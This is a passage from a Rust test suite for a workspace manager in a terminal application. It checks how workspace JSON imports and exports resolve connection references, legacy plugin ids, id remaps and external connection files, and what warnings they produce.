            "returned warning should name the workspace, got: {}",
            result.warnings[0]
        );
        assert!(
            result.warnings[0].contains("Deleted Server"),
            "returned warning should name the missing connection, got: {}",
            result.warnings[0]
        );

        // (c) The same warning is also recorded in the recovery-warning list.
        let warnings = mgr.take_recovery_warnings();
        assert_eq!(warnings.len(), 1);
        assert!(
            warnings[0].message.contains("Broken Setup"),
            "recovery warning should name the workspace, got: {}",
            warnings[0].message
        );
        assert!(
            warnings[0].message.contains("Deleted Server"),
            "recovery warning should name the missing connection, got: {}",
            warnings[0].message
        );
    }

    /// (negative case): a resolvable reference resolves to its id as before
    /// and produces no warning.
    #[test]
    fn import_resolvable_ref_produces_no_warning() {
        let dir = TempDir::new().unwrap();
        let mgr = create_test_manager(&dir);

        let json = r#"{
            "version": "1",
            "workspaces": [{
                "name": "Fine",
                "tabGroups": [{
                    "name": "Main",
                    "layout": { "type": "leaf", "tabs": [{ "connectionRef": "Dev Server" }] }
                }]
            }]
        }"#;
        let name_to_id: HashMap<String, String> =
            [("Dev Server".to_string(), "conn-1".to_string())]
                .into_iter()
                .collect();

        mgr.import_json(json, &name_to_id.into()).unwrap();

        let workspaces = mgr.get_workspaces().unwrap();
        let ws = mgr.load_workspace(&workspaces[0].id).unwrap();
        if let WorkspaceLayoutNode::Leaf { tabs, .. } = &ws.tab_groups[0].layout {
            assert_eq!(tabs[0].connection_ref.as_deref(), Some("conn-1"));
        } else {
            panic!("Expected leaf layout");
        }
        assert!(
            mgr.take_recovery_warnings().is_empty(),
            "a resolvable ref must not produce a warning"
        );
    }

    #[test]
    fn import_resolves_legacy_plugin_type_ids_in_inline_configs() {
        // follow-up (#3343): an export written before the namespacing
        // carries legacy plugin type ids in inline tab configs.
        let dir = TempDir::new().unwrap();
        crate::connection::plugin_type_ids::write_backend_plugin_manifest(
            dir.path(),
            "beta",
            "k8s",
        );
        let mgr = create_test_manager(&dir);
        let json = r#"{
            "version": "1",
            "workspaces": [{
                "name": "Legacy",
                "tabGroups": [{
                    "name": "Main",
                    "layout": {"type": "leaf", "tabs": [
                        {"inlineConfig": {"type": "k8s", "config": {}}},
                        {"inlineConfig": {"type": "mqtt", "config": {}}}
                    ]}
                }]
            }]
        }"#;
        let count = mgr
            .import_json(json, &ConnectionRefMap::default())
            .unwrap()
            .imported_count;
        assert_eq!(count, 1);
        let id = mgr.get_workspaces().unwrap()[0].id.clone();
        let ws = mgr.load_workspace(&id).unwrap();
        let WorkspaceLayoutNode::Leaf { tabs, .. } = &ws.tab_groups[0].layout else {
            panic!("leaf expected");
        };
        let types: Vec<&str> = tabs
            .iter()
            .map(|t| t.inline_config.as_ref().unwrap()["type"].as_str().unwrap())
            .collect();
        // Resolved to the installed plugin; a missing plugin's id is kept.
        assert_eq!(types, ["plugin:beta:k8s", "mqtt"]);
    }

    fn remap(changes: &[(&str, &str)]) -> ConnectionIdRemap {
        let changes: Vec<crate::connection::id_changes::ConnectionIdChange> = changes
            .iter()
            .map(|(o, n)| crate::connection::id_changes::ConnectionIdChange::new(*o, *n))
            .collect();
        ConnectionIdRemap::new(&changes)
    }

    /// Every tab's `connectionRef` of `ws`, in layout order.
    fn refs_of(ws: &WorkspaceDefinition) -> Vec<Option<String>> {
        fn walk(node: &WorkspaceLayoutNode, out: &mut Vec<Option<String>>) {
            match node {
                WorkspaceLayoutNode::Leaf { tabs, .. } => {
                    out.extend(tabs.iter().map(|t| t.connection_ref.clone()))
                }
                WorkspaceLayoutNode::Split { children, .. } => {
                    children.iter().for_each(|c| walk(c, out))
                }
            }
        }
        let mut out = Vec::new();
        ws.tab_groups.iter().for_each(|g| walk(&g.layout, &mut out));
        out
    }

    #[test]
    fn connection_refs_follow_id_changes_across_groups_and_splits_and_persist() {
        let dir = TempDir::new().unwrap();
        let mgr = create_test_manager(&dir);
        let mut ws = multi_group_definition("ws-1", "Multi");
        ws.tab_groups[0].layout = WorkspaceLayoutNode::Split {
            direction: SplitDirection::Horizontal,
            children: vec![
                WorkspaceLayoutNode::Leaf {
                    tabs: vec![WorkspaceTabDef {
                        connection_ref: Some("conn-1".to_string()),
                        inline_config: None,
                        agent_ref: None,
                        title: None,
                        initial_command: None,
                        pending_initial_command: None,
                        inline_config_unconfirmed: false,
                        ..Default::default()
                    }],
                    active_tab_index: None,
                },
                WorkspaceLayoutNode::Leaf {
                    tabs: vec![WorkspaceTabDef {
                        connection_ref: None,
                        inline_config: Some(serde_json::json!({"type": "local"})),
                        agent_ref: None,
                        title: None,
                        initial_command: None,
                        pending_initial_command: None,
                        inline_config_unconfirmed: false,
                        ..Default::default()
                    }],
                    active_tab_index: None,
                },
            ],
            sizes: None,
        };
        mgr.save_workspace(ws).unwrap();

        // A swap: both references exchange in one batch.
        assert!(mgr
            .follow_connection_id_changes(&remap(&[("conn-1", "conn-2"), ("conn-2", "conn-1")]))
            .unwrap());

        let reloaded = WorkspaceManager::new_for_test(dir.path());
        assert_eq!(
            refs_of(&reloaded.load_workspace("ws-1").unwrap()),
            [Some("conn-2".to_string()), None, Some("conn-1".to_string())]
        );
    }

    #[test]
    fn following_unrelated_id_changes_reports_no_change() {
        let dir = TempDir::new().unwrap();
        let mgr = create_test_manager(&dir);
        mgr.save_workspace(sample_definition("ws-1", "One"))
            .unwrap();
        assert!(!mgr
            .follow_connection_id_changes(&remap(&[("zz", "yy")]))
            .unwrap());
        assert_eq!(
            refs_of(&mgr.load_workspace("ws-1").unwrap()),
            [Some("conn-1".to_string())]
        );
    }

    // ── #3625: export/import resolve against the unified connection view ──

    mod unified_view {
        use super::*;
        use crate::connection::config::{ConnectionFolder, SavedConnection};
        use crate::connection::manager::{save_external_file, ConnectionManager};
        use crate::connection::settings::ExternalFileConfig;
        use crate::terminal::backend::ConnectionConfig;
        use std::sync::Arc;

        fn ssh(name: &str, folder: Option<&str>) -> SavedConnection {
            SavedConnection {
                favorite: false,
                extra: Default::default(),
                id: match folder {
                    Some(f) => format!("{f}/{name}"),
                    None => name.to_string(),
                },
                name: name.to_string(),
                config: ConnectionConfig {
                    type_id: "ssh".to_string(),
                    settings: serde_json::json!({"host": "h", "port": 22, "username": "u"}),
                },
                folder_id: folder.map(str::to_string),
                terminal_options: None,
                icon: None,
                icon_color: None,
                icon_emoji: None,
                description: None,
                last_used_at: None,
                source_file: None,
            }
        }

        /// A connection manager in `dir` whose main store holds `main` and
        /// which has one enabled external file holding `external`.
        fn connections(
            dir: &TempDir,
            main: Vec<SavedConnection>,
            external: Vec<SavedConnection>,
        ) -> ConnectionManager {
            let ext = dir.path().join("team.json");
            let ext_str = ext.to_str().unwrap().to_string();
            let mut folder_ids: Vec<String> = external
                .iter()
                .filter_map(|c| c.folder_id.clone())
                .collect();
            folder_ids.sort();
            folder_ids.dedup();
            let folders = folder_ids
                .into_iter()
                .map(|id| ConnectionFolder {
                    icon_color: None,
                    icon_emoji: None,
                    extra: Default::default(),
                    name: id.clone(),
                    id,
                    parent_id: None,
                    is_expanded: true,
                })
                .collect();
            save_external_file(
                &ext_str,
                "Team",
                folders,
                external,
                &crate::credential::NullStore,
            )
            .unwrap();
            let mgr =
                ConnectionManager::new_for_test(dir.path(), Arc::new(crate::credential::NullStore))
                    .unwrap();
            for conn in main {
                mgr.save_connection(conn).unwrap();
            }
            let mut settings = mgr.get_settings();
            settings.external_connection_files = vec![ExternalFileConfig {
                path: ext_str,
                enabled: true,
            }];
            mgr.save_settings(settings).unwrap();
            mgr
        }

        fn workspace_with_ref(conn_ref: &str) -> WorkspaceDefinition {
            let mut def = sample_definition("ws-1", "Team Setup");
            if let WorkspaceLayoutNode::Leaf { tabs, .. } = &mut def.tab_groups[0].layout {
                tabs[0].connection_ref = Some(conn_ref.to_string());
            }
            def
        }

        fn first_ref(mgr: &WorkspaceManager) -> Option<String> {
            let ws = mgr.get_workspaces().unwrap();
            let def = mgr.load_workspace(&ws[0].id).unwrap();
            match &def.tab_groups[0].layout {
                WorkspaceLayoutNode::Leaf { tabs, .. } => tabs[0].connection_ref.clone(),
                _ => panic!("expected leaf layout"),
            }
        }

        fn unified(conns: &ConnectionManager) -> Vec<SavedConnection> {
            conns.load_unified_view().unwrap().connections
        }

        #[test]
        fn external_file_connection_round_trips_by_name() {
            let dir = TempDir::new().unwrap();
            let conns = connections(
                &dir,
                vec![ssh("Local Box", None)],
                vec![ssh("Web", Some("Prod"))],
            );
            let view = unified(&conns);
            let ext_id = view
                .iter()
                .find(|c| c.source_file.is_some())
                .map(|c| c.id.clone())
                .unwrap();

            let ws_dir = TempDir::new().unwrap();
            let src = WorkspaceManager::new_for_test(ws_dir.path());
            src.save_workspace(workspace_with_ref(&ext_id)).unwrap();
            let exported = src
                .export_json(&ConnectionRefMap::for_export(&view))
                .unwrap();
            assert!(exported.warnings.is_empty(), "{:?}", exported.warnings);
            assert!(exported.json.contains("\"connectionRef\": \"Web\""));

            let dst_dir = TempDir::new().unwrap();
            let dst = WorkspaceManager::new_for_test(dst_dir.path());
            let result = dst
                .import_json(&exported.json, &ConnectionRefMap::for_import(&view))
                .unwrap();
            assert_eq!(result.imported_count, 1);
            assert!(result.warnings.is_empty(), "{:?}", result.warnings);
            assert_eq!(first_ref(&dst), Some(ext_id));
        }

        #[test]
        fn id_held_by_main_store_and_external_file_exports_with_warning() {
            let dir = TempDir::new().unwrap();
            let conns = connections(&dir, vec![ssh("Web", None)], vec![ssh("Web", None)]);
            let view = unified(&conns);
            assert_eq!(view.iter().filter(|c| c.id == "Web").count(), 2);

            let ws_dir = TempDir::new().unwrap();
            let src = WorkspaceManager::new_for_test(ws_dir.path());
            src.save_workspace(workspace_with_ref("Web")).unwrap();
            let exported = src
                .export_json(&ConnectionRefMap::for_export(&view))
                .unwrap();
            // The raw id is kept (no portable name) and the user is told why.
            assert!(exported.json.contains("\"connectionRef\": \"Web\""));
            assert_eq!(exported.warnings.len(), 1, "{:?}", exported.warnings);
            let warning = &exported.warnings[0];
            assert!(warning.contains("Team Setup"), "{warning}");
            assert!(warning.contains("main connection store"), "{warning}");
            assert!(warning.contains("team.json"), "{warning}");
        }

        #[test]
        fn name_matching_several_connections_imports_unlinked_with_warning() {
            let dir = TempDir::new().unwrap();
            let conns = connections(&dir, vec![ssh("Web", None)], vec![ssh("Web", Some("Prod"))]);
            let view = unified(&conns);
            let json = r#"{
                "version": "1",
                "workspaces": [{
                    "name": "Imported",
                    "tabGroups": [{
                        "name": "Main",
                        "layout": { "type": "leaf", "tabs": [{ "connectionRef": "Web" }] }
                    }]
                }]
            }"#;

            let ws_dir = TempDir::new().unwrap();
            let mgr = WorkspaceManager::new_for_test(ws_dir.path());
            let result = mgr
                .import_json(json, &ConnectionRefMap::for_import(&view))
                .unwrap();
            assert_eq!(result.imported_count, 1);
            // Never guessed: the tab keeps the raw name, bound to neither id.
            assert_eq!(first_ref(&mgr), Some("Web".to_string()));
            assert_eq!(result.warnings.len(), 1, "{:?}", result.warnings);
            let warning = &result.warnings[0];
            assert!(warning.contains("matches several connections"), "{warning}");
            assert!(warning.contains("team.json"), "{warning}");
        }

        /// An export file written before #3625 (plain `version: "1"`, names
        /// only) still imports, now also resolving names from external files.
        #[test]
        fn pre_3625_export_file_still_imports() {
            let dir = TempDir::new().unwrap();
            let conns = connections(
                &dir,
                vec![ssh("Local Box", None)],
                vec![ssh("Web", Some("Prod"))],
            );
            let view = unified(&conns);
            let web_id = view.iter().find(|c| c.name == "Web").unwrap().id.clone();
            let local_id = view
                .iter()
                .find(|c| c.name == "Local Box")
                .unwrap()
                .id
                .clone();
            let json = r#"{
                "version": "1",
                "workspaces": [{
                    "name": "Legacy",
                    "description": "exported by an older build",
                    "tabGroups": [{
                        "name": "Main",
                        "layout": {
                            "type": "split",
                            "direction": "horizontal",
                            "children": [
                                { "type": "leaf", "tabs": [{ "connectionRef": "Local Box" }] },
                                { "type": "leaf", "tabs": [{ "connectionRef": "Web" }] }
                            ]
                        }
                    }]
                }]
            }"#;

            let ws_dir = TempDir::new().unwrap();
            let mgr = WorkspaceManager::new_for_test(ws_dir.path());
            let result = mgr
                .import_json(json, &ConnectionRefMap::for_import(&view))
                .unwrap();
            assert_eq!(result.imported_count, 1);
            assert!(result.warnings.is_empty(), "{:?}", result.warnings);
            let ws = mgr.get_workspaces().unwrap();
            let def = mgr.load_workspace(&ws[0].id).unwrap();
            let WorkspaceLayoutNode::Split { children, .. } = &def.tab_groups[0].layout else {
                panic!("expected split layout");
            };
            let refs: Vec<Option<String>> = children
                .iter()
                .map(|c| match c {
                    WorkspaceLayoutNode::Leaf { tabs, .. } => tabs[0].connection_ref.clone(),
                    _ => None,
                })
                .collect();
            assert_eq!(refs, vec![Some(local_id), Some(web_id)]);
        }
    }
}

#[cfg(test)]
#[path = "manager_folder_tests.rs"]
mod folder_tests;
